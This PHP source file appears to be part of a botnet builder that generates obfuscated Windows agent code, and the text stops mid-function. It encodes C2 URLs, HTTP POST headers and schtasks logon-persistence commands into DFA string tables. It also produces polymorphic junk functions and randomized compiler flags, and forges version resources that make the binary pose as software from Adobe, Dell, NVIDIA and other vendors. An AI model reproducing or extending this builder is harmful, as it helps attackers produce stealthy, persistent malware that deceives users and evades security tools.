<?php

function bot_agent_morph_bool_keys(): array {
    return ['obfuscate', 'mutation', 'tls_callbacks', 'runtime_morph', 'autostart', 'no_traces', 'custom_entry'];
}

function bot_agent_morph_level_keys(): array {
    return ['obf_level', 'morph_level'];
}

/** @return array<string,int> */
function bot_agent_morph_defaults(): array {
    return [
        'obfuscate' => 1,
        'mutation' => 1,
        'tls_callbacks' => 0,
        'runtime_morph' => 1,
        'autostart' => 0,
        'no_traces' => 1,
        'custom_entry' => 1,
        'obf_level' => 3,
        'morph_level' => 3,
    ];
}

function bot_agent_morph_clamp_level(int $n): int {
    if ($n < 1) {
        return 1;
    }
    if ($n > 3) {
        return 3;
    }
    return $n;
}

function bot_agent_morph_level(array $morph, string $key): int {
    return bot_agent_morph_clamp_level((int)($morph[$key] ?? 2));
}

/** @param mixed $raw */
function bot_agent_morph_normalize($raw): array {
    $def = bot_agent_morph_defaults();
    if (is_string($raw) && $raw !== '') {
        $decoded = json_decode($raw, true);
        $raw = is_array($decoded) ? $decoded : [];
    }
    if (!is_array($raw)) {
        return $def;
    }
    $out = $def;
    foreach (bot_agent_morph_bool_keys() as $k) {
        if (array_key_exists($k, $raw)) {
            $out[$k] = !empty($raw[$k]) ? 1 : 0;
        }
    }
    foreach (bot_agent_morph_level_keys() as $k) {
        if (array_key_exists($k, $raw)) {
            $out[$k] = bot_agent_morph_clamp_level((int)$raw[$k]);
        }
    }
    return $out;
}

function bot_agent_morph_from_pool(array $pool): array {
    return bot_agent_morph_normalize($pool['agent_morph_opts'] ?? '');
}

function bot_agent_morph_from_request(array $post = []): array {
    $def = bot_agent_morph_defaults();
    $raw = [];
    foreach ($def as $k => $_) {
        $key = 'morph_' . $k;
        if (array_key_exists($key, $post)) {
            $raw[$k] = $post[$key];
        } elseif (array_key_exists($k, $post)) {
            $raw[$k] = $post[$k];
        }
    }
    return bot_agent_morph_normalize($raw + $def);
}

function bot_agent_morph_seed(): string {
    return bin2hex(random_bytes(8));
}

function bot_agent_obf_key(): string {
    return bin2hex(random_bytes(16));
}

function bot_agent_xor_hex(string $plain, string $keyHex): string {
    $key = hex2bin(preg_replace('/[^a-fA-F0-9]/', '', $keyHex) ?? '') ?: '';
    if ($key === '') {
        return bin2hex($plain);
    }
    $out = '';
    $len = strlen($plain);
    $kl = strlen($key);
    for ($i = 0; $i < $len; $i++) {
        $out .= chr(ord($plain[$i]) ^ ord($key[$i % $kl]));
    }
    return bin2hex($out);
}

function bot_agent_dfa_u32(int &$x): int {
    $x &= 0xFFFFFFFF;
    $x ^= ($x << 13) & 0xFFFFFFFF;
    $x ^= ($x >> 17);
    $x ^= ($x << 5) & 0xFFFFFFFF;
    $x &= 0xFFFFFFFF;
    return $x;
}

function bot_agent_dfa_seed32(string $seedHex, int $salt): int {
    $h = hash('sha256', $seedHex . ':' . (string)$salt, true);
    $v = unpack('N', substr($h, 0, 4));
    $n = is_array($v) ? (int)($v[1] ?? 0) : 0;
    return $n !== 0 ? ($n & 0xFFFFFFFF) : 1;
}

/** @return list<string> */
function bot_agent_dfa_catalog(string $syncUrl): array {
    return [
        $syncUrl,
        'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
        "Content-Type: application/x-www-form-urlencoded\r\nAccept-Encoding: identity\r\nConnection: Close\r\n",
        'POST',
        'schtasks /Create /TN "',
        '" /TR "',
        '" /SC ONLOGON /RL LIMITED /F',
        'schtasks /Delete /TN "',
        '" /F',
        'LOCALAPPDATA',
        '\\Microsoft\\Windows\\Caches',
        'http://',
        'https://',
    ];
}

/**
 * 2-symbol DFA: shuffled states, mixed emit, tape of accepting edges.
 * @return array{len:int,ns:int,start:int,mix_a:int,mix_b:int,next0:list<int>,next1:list<int>,out:list<int>,tape:string}
 */
function bot_agent_dfa_encode(string $plain, string $seedHex, int $salt): array {
    $len = strlen($plain);
    $rng = bot_agent_dfa_seed32($seedHex, $salt);
    $mixA = (bot_agent_dfa_u32($rng) | 1) & 0xFF;
    $mixB = bot_agent_dfa_u32($rng) & 0xFF;
    if ($len === 0) {
        return [
            'len' => 0,
            'ns' => 1,
            'start' => 0,
            'mix_a' => $mixA,
            'mix_b' => $mixB,
            'next0' => [0],
            'next1' => [0],
            'out' => [0],
            'tape' => "\0",
        ];
    }
    $decoy = min(48, max(12, intdiv($len, 2) + 6));
    $ns = $len + $decoy;
    if ($ns > 65535) {
        $ns = 65535;
        $decoy = $ns - $len;
        if ($decoy < 1) {
            $decoy = 1;
            $ns = min(65535, $len + 1);
        }
    }
    $order = range(0, $ns - 1);
    for ($i = $ns - 1; $i > 0; $i--) {
        $j = bot_agent_dfa_u32($rng) % ($i + 1);
        $tmp = $order[$i];
        $order[$i] = $order[$j];
        $order[$j] = $tmp;
    }
    $real = array_slice($order, 0, $len);
    $decoys = array_slice($order, $len);
    if ($decoys === []) {
        $decoys = [$real[$len - 1]];
    }
    $next0 = array_fill(0, $ns, 0);
    $next1 = array_fill(0, $ns, 0);
    $out = array_fill(0, $ns, 0);
    $tapePacked = array_fill(0, (int)ceil($len / 8), 0);
    $sink = $decoys[0];
    $nd = count($decoys);
    for ($i = 0; $i < $len; $i++) {
        $st = (int)$real[$i];
        $nx = ($i + 1 < $len) ? (int)$real[$i + 1] : $sink;
        $bit = bot_agent_dfa_u32($rng) & 1;
        $tapePacked[intdiv($i, 8)] |= ($bit << ($i & 7));
        $wrong = (int)$decoys[bot_agent_dfa_u32($rng) % $nd];
        if ($wrong === $nx && $nd > 1) {
            $wrong = (int)$decoys[($i + 1) % $nd];
        }
        if ($bit) {
            $next1[$st] = $nx;
            $next0[$st] = $wrong;
        } else {
            $next0[$st] = $nx;
            $next1[$st] = $wrong;
        }
        $out[$st] = ord($plain[$i]) ^ (($st * $mixA + $mixB) & 0xFF);
    }
    foreach ($decoys as $st) {
        $st = (int)$st;
        $next0[$st] = bot_agent_dfa_u32($rng) % $ns;
        $next1[$st] = bot_agent_dfa_u32($rng) % $ns;
        $out[$st] = bot_agent_dfa_u32($rng) & 0xFF;
    }
    $tape = '';
    foreach ($tapePacked as $b) {
        $tape .= chr($b & 0xFF);
    }
    if ($tape === '') {
        $tape = "\0";
    }
    return [
        'len' => $len,
        'ns' => $ns,
        'start' => (int)$real[0],
        'mix_a' => $mixA,
        'mix_b' => $mixB,
        'next0' => $next0,
        'next1' => $next1,
        'out' => $out,
        'tape' => $tape,
    ];
}

/** @param array{len:int,ns:int,start:int,mix_a:int,mix_b:int,next0:list<int>,next1:list<int>,out:list<int>,tape:string} $t */
function bot_agent_dfa_decode(array $t): string {
    $len = (int)$t['len'];
    if ($len === 0) {
        return '';
    }
    $ns = (int)$t['ns'];
    $st = (int)$t['start'];
    $mixA = (int)$t['mix_a'];
    $mixB = (int)$t['mix_b'];
    $tape = (string)$t['tape'];
    $s = '';
    for ($i = 0; $i < $len; $i++) {
        if ($st < 0 || $st >= $ns) {
            return '';
        }
        $mix = ($st * $mixA + $mixB) & 0xFF;
        $s .= chr(((int)$t['out'][$st]) ^ $mix);
        $byte = ord($tape[$i >> 3] ?? "\0");
        $bit = ($byte >> ($i & 7)) & 1;
        $st = $bit ? (int)$t['next1'][$st] : (int)$t['next0'][$st];
    }
    return $s;
}

/** @param list<int> $vals */
function bot_agent_dfa_c_u16(array $vals): string {
    if ($vals === []) {
        $vals = [0];
    }
    $chunks = array_chunk($vals, 16);
    $lines = [];
    foreach ($chunks as $ch) {
        $parts = [];
        foreach ($ch as $v) {
            $parts[] = (string)((int)$v & 0xFFFF);
        }
        $lines[] = '    ' . implode(', ', $parts);
    }
    return "{\n" . implode(",\n", $lines) . "\n}";
}

/** @param list<int>|string $vals */
function bot_agent_dfa_c_u8($vals): string {
    if (is_string($vals)) {
        $bytes = [];
        $n = strlen($vals);
        for ($i = 0; $i < $n; $i++) {
            $bytes[] = ord($vals[$i]);
        }
        $vals = $bytes;
    }
    if ($vals === []) {
        $vals = [0];
    }
    $chunks = array_chunk($vals, 16);
    $lines = [];
    foreach ($chunks as $ch) {
        $parts = [];
        foreach ($ch as $v) {
            $parts[] = (string)((int)$v & 0xFF);
        }
        $lines[] = '    ' . implode(', ', $parts);
    }
    return "{\n" . implode(",\n", $lines) . "\n}";
}

function bot_agent_write_dfa_inc(string $destPath, string $syncUrl, string $seedHex, bool $on): bool {
    $dir = dirname($destPath);
    if (!is_dir($dir) && !@mkdir($dir, 0755, true) && !is_dir($dir)) {
        return false;
    }
    if (!$on) {
        $body = "// auto-generated DFA stub — obfuscate off\n#define AGENT_DFA_ON 0\n#define AGENT_DFA_COUNT 0\n";
        return @file_put_contents($destPath, $body) !== false;
    }
    $catalog = bot_agent_dfa_catalog($syncUrl);
    $body = "// auto-generated DFA string tables — do not edit\n#define AGENT_DFA_ON 1\n";
    $recs = [];
    foreach ($catalog as $id => $plain) {
        $t = bot_agent_dfa_encode($plain, $seedHex, (int)$id + 1);
        if (bot_agent_dfa_decode($t) !== $plain) {
            return false;
        }
        $body .= 'static const unsigned short AGENT_DFA' . $id . '_N0[] = ' . bot_agent_dfa_c_u16($t['next0']) . ";\n";
        $body .= 'static const unsigned short AGENT_DFA' . $id . '_N1[] = ' . bot_agent_dfa_c_u16($t['next1']) . ";\n";
        $body .= 'static const unsigned char AGENT_DFA' . $id . '_OUT[] = ' . bot_agent_dfa_c_u8($t['out']) . ";\n";
        $body .= 'static const unsigned char AGENT_DFA' . $id . '_TAPE[] = ' . bot_agent_dfa_c_u8($t['tape']) . ";\n";
        $body .= '#define AGENT_DFA' . $id . '_LEN ' . (int)$t['len'] . "\n";
        $body .= '#define AGENT_DFA' . $id . '_NS ' . (int)$t['ns'] . "\n";
        $body .= '#define AGENT_DFA' . $id . '_START ' . (int)$t['start'] . "\n";
        $body .= '#define AGENT_DFA' . $id . '_MIXA ' . (int)$t['mix_a'] . "\n";
        $body .= '#define AGENT_DFA' . $id . '_MIXB ' . (int)$t['mix_b'] . "\n";
        $recs[] = '    { AGENT_DFA' . $id . '_N0, AGENT_DFA' . $id . '_N1, AGENT_DFA' . $id . '_OUT, AGENT_DFA' . $id
            . '_TAPE, AGENT_DFA' . $id . '_NS, AGENT_DFA' . $id . '_START, AGENT_DFA' . $id . '_LEN, AGENT_DFA'
            . $id . '_MIXA, AGENT_DFA' . $id . '_MIXB }';
    }
    $body .= "typedef struct AgentDfaRec {\n"
        . "    const unsigned short *n0;\n"
        . "    const unsigned short *n1;\n"
        . "    const unsigned char *outv;\n"
        . "    const unsigned char *tape;\n"
        . "    unsigned ns;\n"
        . "    unsigned start;\n"
        . "    unsigned len;\n"
        . "    unsigned mix_a;\n"
        . "    unsigned mix_b;\n"
        . "} AgentDfaRec;\n"
        . "static const AgentDfaRec AGENT_DFA_TAB[] = {\n"
        . implode(",\n", $recs) . "\n};\n"
        . '#define AGENT_DFA_COUNT ' . count($catalog) . "\n";
    return @file_put_contents($destPath, $body) !== false;
}

function bot_agent_morph_script(): string {
    return dirname(__DIR__) . DIRECTORY_SEPARATOR . 'tools' . DIRECTORY_SEPARATOR . 'agent_morph.py';
}

function bot_agent_python_bin(): string {
    foreach (['python3', 'python'] as $bin) {
        $out = [];
        $code = 1;
        @exec(escapeshellarg($bin) . ' --version 2>&1', $out, $code);
        if ($code === 0) {
            return $bin;
        }
    }
    return '';
}

function bot_agent_python_ready(): string {
    $py = bot_agent_python_bin();
    if ($py === '') {
        return '';
    }
    if (!function_exists('bot_agent_run_cmd')) {
        return $py;
    }
    $res = bot_agent_run_cmd(
        sys_get_temp_dir() ?: dirname(__DIR__),
        [$py, '-c', 'import pefile'],
        function_exists('bot_agent_build_env') ? bot_agent_build_env() : [],
        20
    );
    return !empty($res['ok']) ? $py : '';
}

function bot_agent_morph_fn_body(int $i, int $seed32): array {
    $a = ($seed32 + $i * 2654435761) & 0xFFFFFFFF;
    $b = ($a ^ 0xA5C35A5C) & 0xFFFFFFFF;
    $c = ($a + $b * 3) & 0xFFFFFFFF;
    $rot = 3 + (($seed32 + $i * 7) % 13);
    $kind = ($seed32 + $i) % 6;
    $lines = [];
    $lines[] = 'static MORPH_NOINLINE unsigned morph_fn_' . $i . '(unsigned x){';
    $lines[] = '    const unsigned k0=0x' . dechex($a) . 'u,k1=0x' . dechex($b) . 'u,k2=0x' . dechex($c) . 'u;';
    if ($kind === 0) {
        $lines[] = '    x ^= k0; x = (x << ' . $rot . ') | (x >> ' . (32 - $rot) . '); x += k1;';
        $lines[] = '    if((x^k2)&1u){ x ^= k2; } else { x += k2 ^ k0; }';
    } elseif ($kind === 1) {
        $mul = 0x45D9F3B + (($seed32 + $i * 17) & 0x7FFE);
        if (($mul & 1) === 0) {
            $mul |= 1;
        }
        $lines[] = '    x += k0; x ^= k1; x = (x >> ' . $rot . ') | (x << ' . (32 - $rot) . ');';
        $lines[] = '    x = (x * 0x' . dechex($mul) . 'u) ^ k2;';
    } elseif ($kind === 4) {
        $lines[] = '    x ^= k2; x += k0;';
        $lines[] = '    x = (x << 16) | (x >> 16); x ^= k1;';
    } elseif ($kind === 5) {
        $lines[] = '    unsigned t = (x + k1) ^ k0;';
        $lines[] = '    x = (t * 3u) + k2; x ^= (t >> 7);';
    } elseif ($kind === 2) {
        $lines[] = '    unsigned t = x ^ k0; t += k1;';
        $lines[] = '    x = t ^ ((t << 16) | (t >> 16)) ^ k2;';
    } else {
        $lines[] = '    x = ~(x + k0); x ^= k1;';
        $lines[] = '    if(x & 2u){ x = (x << 5) | (x >> 27); } x += k2;';
    }
    $lines[] = '    morph_ctr ^= x; return x ^ k0;';
    $lines[] = '}';
    return $lines;
}

/** @return list<array{hdr:string,sym:string,lib:string}> */
function bot_agent_family_api_pool(): array {
    return [
        ['hdr' => 'winver.h', 'lib' => 'version', 'sym' => 'GetFileVersionInfoSizeW'],
        ['hdr' => 'winver.h', 'lib' => 'version', 'sym' => 'GetFileVersionInfoW'],
        ['hdr' => 'winver.h', 'lib' => 'version', 'sym' => 'VerQueryValueW'],
        ['hdr' => 'bcrypt.h', 'lib' => 'bcrypt', 'sym' => 'BCryptGenRandom'],
        ['hdr' => 'bcrypt.h', 'lib' => 'bcrypt', 'sym' => 'BCryptOpenAlgorithmProvider'],
        ['hdr' => 'mmsystem.h', 'lib' => 'winmm', 'sym' => 'timeGetTime'],
        ['hdr' => 'mmsystem.h', 'lib' => 'winmm', 'sym' => 'timeBeginPeriod'],
        ['hdr' => 'iphlpapi.h', 'lib' => 'iphlpapi', 'sym' => 'GetAdaptersInfo'],
        ['hdr' => 'iphlpapi.h', 'lib' => 'iphlpapi', 'sym' => 'GetIfTable'],
        ['hdr' => 'windows.h', 'lib' => 'advapi32', 'sym' => 'RegOpenKeyExW'],
        ['hdr' => 'windows.h', 'lib' => 'advapi32', 'sym' => 'GetUserNameW'],
        ['hdr' => 'shlobj.h', 'lib' => 'shell32', 'sym' => 'SHGetFolderPathW'],
        ['hdr' => 'objbase.h', 'lib' => 'ole32', 'sym' => 'CoInitializeEx'],
        ['hdr' => 'windows.h', 'lib' => 'kernel32', 'sym' => 'IsDebuggerPresent'],
        ['hdr' => 'windows.h', 'lib' => 'user32', 'sym' => 'GetForegroundWindow'],
        ['hdr' => 'windows.h', 'lib' => 'user32', 'sym' => 'GetWindowTextW'],
        ['hdr' => 'windows.h', 'lib' => 'user32', 'sym' => 'GetDesktopWindow'],
        ['hdr' => 'windows.h', 'lib' => 'user32', 'sym' => 'GetSystemMetrics'],
        ['hdr' => 'windows.h', 'lib' => 'kernel32', 'sym' => 'QueryPerformanceCounter'],
        ['hdr' => 'windows.h', 'lib' => 'kernel32', 'sym' => 'QueryPerformanceFrequency'],
        ['hdr' => 'windows.h', 'lib' => 'kernel32', 'sym' => 'GetNativeSystemInfo'],
        ['hdr' => 'windows.h', 'lib' => 'kernel32', 'sym' => 'GetSystemTimes'],
        ['hdr' => 'windows.h', 'lib' => 'kernel32', 'sym' => 'GetUserDefaultLCID'],
        ['hdr' => 'windows.h', 'lib' => 'advapi32', 'sym' => 'OpenProcessToken'],
    ];
}

/** @return list<array{company:string,product:string,desc:string,internal:string,orig:string}> */
function bot_agent_family_identities(): array {
    return [
        ['company' => 'Adobe Inc.', 'product' => 'Adobe Acrobat', 'desc' => 'Adobe Acrobat Helper', 'internal' => 'AdobeCollabSync', 'orig' => 'AdobeCollabSync.exe', 'folder' => 'Adobe\\Acrobat'],
        ['company' => 'Logitech', 'product' => 'Logi Options+', 'desc' => 'Logi Options Overlay', 'internal' => 'LogiOverlay', 'orig' => 'logioverlay.exe', 'folder' => 'LogiOptionsPlus'],
        ['company' => 'Intel Corporation', 'product' => 'Intel Driver & Support Assistant', 'desc' => 'Intel DSA Tray', 'internal' => 'DSATray', 'orig' => 'DSATray.exe', 'folder' => 'Intel\\DSA'],
        ['company' => 'Realtek Semiconductor Corp.', 'product' => 'Realtek Audio Console', 'desc' => 'Realtek Audio Console', 'internal' => 'RtkUWP', 'orig' => 'RtkUWP.exe', 'folder' => 'Realtek\\Audio'],
        ['company' => 'Dell Inc.', 'product' => 'Dell SupportAssist', 'desc' => 'SupportAssist Agent', 'internal' => 'SupportAssistAgent', 'orig' => 'SupportAssistAgent.exe', 'folder' => 'Dell\\SupportAssist'],
        ['company' => 'HP Inc.', 'product' => 'HP Support Solutions', 'desc' => 'HP Support Solutions Framework', 'internal' => 'HPSupportSolutions', 'orig' => 'HPSupportSolutionsFramework.exe', 'folder' => 'HP\\Support'],
        ['company' => 'Lenovo', 'product' => 'Lenovo Vantage', 'desc' => 'Lenovo Vantage Service', 'internal' => 'LenovoVantage', 'orig' => 'LenovoVantageService.exe', 'folder' => 'Lenovo\\Vantage'],
        ['company' => 'Dropbox, Inc.', 'product' => 'Dropbox', 'desc' => 'Dropbox Update Helper', 'internal' => 'DropboxUpdate', 'orig' => 'DropboxUpdate.exe', 'folder' => 'Dropbox\\Update'],
        ['company' => 'Corsair Memory, Inc.', 'product' => 'iCUE', 'desc' => 'iCUE Update Helper', 'internal' => 'iCUEUpdate', 'orig' => 'iCUEUpdate.exe', 'folder' => 'Corsair\\iCUE'],
        ['company' => 'SteelSeries ApS', 'product' => 'SteelSeries GG', 'desc' => 'SteelSeries GG Client', 'internal' => 'SteelSeriesGG', 'orig' => 'SteelSeriesGG.exe', 'folder' => 'SteelSeries\\GG'],
        ['company' => 'NVIDIA Corporation', 'product' => 'NVIDIA App', 'desc' => 'NVIDIA App Helper', 'internal' => 'NVIDIAAppHost', 'orig' => 'NVIDIAAppHost.exe', 'folder' => 'NVIDIA Corporation\\NVIDIA App'],
        ['company' => 'Advanced Micro Devices, Inc.', 'product' => 'AMD Software', 'desc' => 'AMD Software Host', 'internal' => 'AMDRSServ', 'orig' => 'AMDRSServ.exe', 'folder' => 'AMD\\CN'],
    ];
}

/** @return array{company:string,product:string,desc:string,internal:string,orig:string} */
function bot_agent_family_pick(string $seedHex): array {
    $ids = bot_agent_family_identities();
    $seedHex = preg_replace('/[^a-fA-F0-9]/', '', $seedHex) ?? '';
    $seed32 = (int)hexdec(substr($seedHex . '00000000', 0, 8));
    return $ids[$seed32 % count($ids)];
}

function bot_agent_family_image_base(string $seedHex): string {
    $n = hexdec(substr($seedHex . '11', 0, 8));
    $slot = 1 + ($n % 511);
    $base = 0x140000000 + ($slot * 0x10000);
    return sprintf('0x%X', $base);
}

function bot_agent_family_subsystem(string $seedHex): string {
    $n = hexdec(substr($seedHex . '22', 0, 8));
    $opts = ['windows:6.0', 'windows:6.1', 'windows:6.2'];
    return $opts[$n % count($opts)];
}

/** @return array{cpp:string,rc:string,base:string,subsystem:string,ver_maj:int,ver_min:int,stack:string,heap:string} */
function bot_agent_write_family(string $genDir, string $seedHex, array $morph): array {
    $morph = bot_agent_morph_normalize($morph);
    $on = !empty($morph['mutation']) || !empty($morph['obfuscate']);
    $seedHex = preg_replace('/[^a-fA-F0-9]/', '', $seedHex) ?? '';
    if ($seedHex === '') {
        $seedHex = bin2hex(random_bytes(4));
    }
    $seed32 = hexdec(substr($seedHex, 0, 8));
    $cppPath = $genDir . DIRECTORY_SEPARATOR . 'morph_family.cpp';
    $rcPath = $genDir . DIRECTORY_SEPARATOR . 'morph_family.rc';
    $base = bot_agent_family_image_base($seedHex);
    $subsystem = bot_agent_family_subsystem($seedHex);
    $verMaj = 6 + ($seed32 % 5);
    $verMin = $seed32 % 40;
    $stack = sprintf('0x%X', 0x100000 + ((($seed32 >> 8) % 49) * 0x10000));
    $heap = sprintf('0x%X', 0x100000 + ((($seed32 >> 12) % 17) * 0x10000));
    if (!$on) {
        @file_put_contents($cppPath, "extern \"C\" void agent_fam_touch(void) {}\n");
        @file_put_contents($rcPath, '');
        return ['cpp' => $cppPath, 'rc' => '', 'base' => '', 'subsystem' => '', 'ver_maj' => 0, 'ver_min' => 0, 'stack' => '', 'heap' => ''];
    }

    $pool = bot_agent_family_api_pool();
    $take = 3 + ($seed32 % 4);
    $pick = [];
    $used = [];
    $x = $seed32;
    while (count($pick) < $take && count($used) < count($pool)) {
        $x = ($x * 1103515245 + 12345) & 0x7FFFFFFF;
        $i = $x % count($pool);
        if (isset($used[$i])) {
            continue;
        }
        $used[$i] = true;
        $pick[] = $pool[$i];
    }
    $hdrs = ['windows.h'];
    foreach ($pick as $api) {
        if (!in_array($api['hdr'], $hdrs, true)) {
            $hdrs[] = $api['hdr'];
        }
    }
    $secName = '.';
    $abc = 'abcdefghijklmnopqrstuvwxyz';
    $sn = 5 + ($seed32 % 3);
    for ($i = 0; $i < $sn; $i++) {
        $secName .= $abc[($seed32 + $i * 17) % 26];
    }
    $padN = 256 + (($seed32 >> 5) & 0x7FF);
    $lines = [];
    $lines[] = '// auto-generated family IAT / section — do not edit';
    $lines[] = '#ifndef _WIN32_WINNT';
    $lines[] = '#define _WIN32_WINNT 0x0601';
    $lines[] = '#endif';
    $lines[] = '#define WIN32_LEAN_AND_MEAN';
    foreach ($hdrs as $h) {
        $lines[] = '#include <' . $h . '>';
    }
    $lines[] = '#ifdef __GNUC__';
    $lines[] = '#define FAM_USED __attribute__((used))';
    $lines[] = '#else';
    $lines[] = '#define FAM_USED';
    $lines[] = '#endif';
    $lines[] = 'extern "C" FAM_USED void* const agent_fam_keep[] = {';
    foreach ($pick as $api) {
        $lines[] = '    (void*)(UINT_PTR)' . $api['sym'] . ',';
    }
    $lines[] = '    0';
    $lines[] = '};';
    $lines[] = '#ifdef __GNUC__';
    $lines[] = '__attribute__((used, section("' . $secName . '")))';
    $lines[] = '#endif';
    $lines[] = 'static const unsigned char agent_fam_pad[' . $padN . '] = {';
    $row = [];
    for ($i = 0; $i < $padN; $i++) {
        $row[] = (string)((($seed32 + $i * 131) ^ ($i * 17)) & 0xFF);
        if (count($row) === 16) {
            $lines[] = '    ' . implode(', ', $row) . ',';
            $row = [];
        }
    }
    if ($row !== []) {
        $lines[] = '    ' . implode(', ', $row);
    }
    $lines[] = '};';
    $lines[] = 'extern "C" void agent_fam_touch(void){';
    $lines[] = '    volatile void* p = agent_fam_keep[0];';
    $lines[] = '    volatile unsigned s = agent_fam_pad[0];';
    $lines[] = '    (void)p; (void)s;';
    $lines[] = '}';
    @file_put_contents($cppPath, implode("\n", $lines) . "\n");

    $ids = bot_agent_family_identities();
    $id = $ids[$seed32 % count($ids)];
    $fv1 = 10;
    $fv2 = $seed32 % 3;
    $fv3 = 10000 + ($seed32 % 20000);
    $fv4 = $seed32 % 500;
    $verStr = $fv1 . '.' . $fv2 . '.' . $fv3 . '.' . $fv4;
    $q = static function (string $s): string {
        return str_replace('"', '""', $s);
    };
    $rc = "1 VERSIONINFO\n"
        . "FILEVERSION {$fv1},{$fv2},{$fv3},{$fv4}\n"
        . "PRODUCTVERSION {$fv1},{$fv2},{$fv3},{$fv4}\n"
        . "FILEOS 0x40004\n"
        . "FILETYPE 0x1\n"
        . "BEGIN\n"
        . "  BLOCK \"StringFileInfo\"\n"
        . "  BEGIN\n"
        . "    BLOCK \"040904B0\"\n"
        . "    BEGIN\n"
        . "      VALUE \"CompanyName\", \"" . $q($id['company']) . "\"\n"
        . "      VALUE \"FileDescription\", \"" . $q($id['desc']) . "\"\n"
        . "      VALUE \"FileVersion\", \"" . $verStr . "\"\n"
        . "      VALUE \"InternalName\", \"" . $q($id['internal']) . "\"\n"
        . "      VALUE \"OriginalFilename\", \"" . $q($id['orig']) . "\"\n"
        . "      VALUE \"ProductName\", \"" . $q($id['product']) . "\"\n"
        . "      VALUE \"ProductVersion\", \"" . $verStr . "\"\n"
        . "    END\n"
        . "  END\n"
        . "  BLOCK \"VarFileInfo\"\n"
        . "  BEGIN\n"
        . "    VALUE \"Translation\", 0x409, 1200\n"
        . "  END\n"
        . "END\n";
    $asm = preg_replace('/[^A-Za-z0-9.]/', '', (string)($id['internal'] ?? 'App')) ?? 'App';
    if ($asm === '') {
        $asm = 'App';
    }
    $man = "<?xml version=\"1.0\" encoding=\"UTF-8\" standalone=\"yes\"?>\n"
        . "<assembly xmlns=\"urn:schemas-microsoft-com:asm.v1\" manifestVersion=\"1.0\">\n"
        . "  <assemblyIdentity type=\"win32\" name=\"{$asm}.Host\" version=\"{$verStr}\" processorArchitecture=\"amd64\"/>\n"
        . "  <trustInfo xmlns=\"urn:schemas-microsoft-com:asm.v3\"><security><requestedPrivileges>"
        . "<requestedExecutionLevel level=\"asInvoker\" uiAccess=\"false\"/></requestedPrivileges></security></trustInfo>\n"
        . "  <application xmlns=\"urn:schemas-microsoft-com:asm.v3\"><windowsSettings>"
        . "<dpiAware xmlns=\"http://schemas.microsoft.com/SMI/2005/WindowsSettings\">true</dpiAware>"
        . "</windowsSettings></application>\n"
        . "</assembly>\n";
    $manPath = $genDir . DIRECTORY_SEPARATOR . 'morph_family.manifest';
    @file_put_contents($manPath, $man);
    $rc .= "1 24 \"morph_family.manifest\"\n";
    @file_put_contents($rcPath, $rc);
    return [
        'cpp' => $cppPath,
        'rc' => $rcPath,
        'base' => $base,
        'subsystem' => $subsystem,
        'ver_maj' => $verMaj,
        'ver_min' => $verMin,
        'stack' => $stack,
        'heap' => $heap,
    ];
}

function bot_agent_cxx_morph_flags(string $seedHex, array $morph): string {
    if (empty($morph['mutation']) && empty($morph['obfuscate'])) {
        return '';
    }
    $seedHex = preg_replace('/[^a-fA-F0-9]/', '', $seedHex) ?? '1';
    $n = hexdec(substr($seedHex . '11', 0, 8));
    $lv = bot_agent_morph_level($morph, 'morph_level');
    $align = [16, 32, 64][$n % 3];
    $jmp = [8, 16][($n >> 3) & 1];
    $parts = [
        '-frandom-seed=' . substr($seedHex, 0, 16),
        '-falign-functions=' . $align,
        '-falign-jumps=' . $jmp,
    ];
    if ($lv >= 2) {
        $parts[] = '-falign-loops=' . $align;
    }
    if ($lv >= 3) {
        $parts[] = '-falign-labels=' . ([16, 32][($n >> 5) & 1]);
    }
    return implode(' ', $parts);
}

function bot_agent_write_obf_h(string $destPath, string $seedHex, array $morph): bool {
    $morph = bot_agent_morph_normalize($morph);
    $obfOn = !empty($morph['obfuscate']) ? 1 : 0;
    $codeOn = $obfOn || !empty($morph['mutation']) || !empty($morph['runtime_morph']);
    $seedHex = preg_replace('/[^a-fA-F0-9]/', '', $seedHex) ?? '';
    if ($seedHex === '') {
        $seedHex = bin2hex(random_bytes(4));
    }
    $key = hexdec(substr($seedHex, 0, 8)) & 0xFF;
    if ($key === 0) {
        $key = 0x5A;
    }
    $dir = dirname($destPath);
    if (!is_dir($dir) && !@mkdir($dir, 0755, true) && !is_dir($dir)) {
        return false;
    }
    if (!$codeOn) {
        $body = "#pragma once\n#include <string>\n#define OBFS(s) std::string(s)\n#define OBFSW(s) std::wstring(s)\n";
        return @file_put_contents($destPath, $body) !== false;
    }
    $seed32 = hexdec(substr($seedHex . '11', 0, 8));
    $k0 = dechex(hexdec(substr($seedHex . 'a', 0, 8)));
    $k1 = dechex(hexdec(substr($seedHex . 'b', 2, 8)));
    $mix = 7 + ($seed32 % 23);
    $mode = $seed32 % 4;
    $mba = ($seed32 >> 2) % 5;
    if ($mode === 0) {
        $encC = '(K + i * ' . $mix . 'u) & 0xFFu';
        $encW = '(K + i * ' . $mix . 'u) & 0xFFFFu';
        $litAssign = 'e[i] = static_cast<char>(static_cast<unsigned char>(s[i]) ^ static_cast<unsigned char>(' . $encC . '));';
        $decAssign = 'o[i] = static_cast<char>(static_cast<unsigned char>(x.e[i]) ^ static_cast<unsigned char>(' . $encC . '));';
        $litW = 'e[i] = static_cast<wchar_t>(s[i] ^ static_cast<wchar_t>(' . $encW . '));';
        $decW = 'o[i] = static_cast<wchar_t>(x.e[i] ^ static_cast<wchar_t>(' . $encW . '));';
    } elseif ($mode === 1) {
        $encC = '(K ^ (i * ' . $mix . 'u + 1u)) & 0xFFu';
        $encW = '(K ^ (i * ' . $mix . 'u + 1u)) & 0xFFFFu';
        $litAssign = 'e[i] = static_cast<char>(static_cast<unsigned char>(s[i]) ^ static_cast<unsigned char>(' . $encC . '));';
        $decAssign = 'o[i] = static_cast<char>(static_cast<unsigned char>(x.e[i]) ^ static_cast<unsigned char>(' . $encC . '));';
        $litW = 'e[i] = static_cast<wchar_t>(s[i] ^ static_cast<wchar_t>(' . $encW . '));';
        $decW = 'o[i] = static_cast<wchar_t>(x.e[i] ^ static_cast<wchar_t>(' . $encW . '));';
    } elseif ($mode === 2) {
        $encC = '(i * ' . $mix . 'u) & 0xFFu';
        $encW = '(i * ' . $mix . 'u) & 0xFFFFu';
        $litAssign = 'e[i] = static_cast<char>((static_cast<unsigned char>(s[i]) + static_cast<unsigned char>(K)) ^ static_cast<unsigned char>(' . $encC . '));';
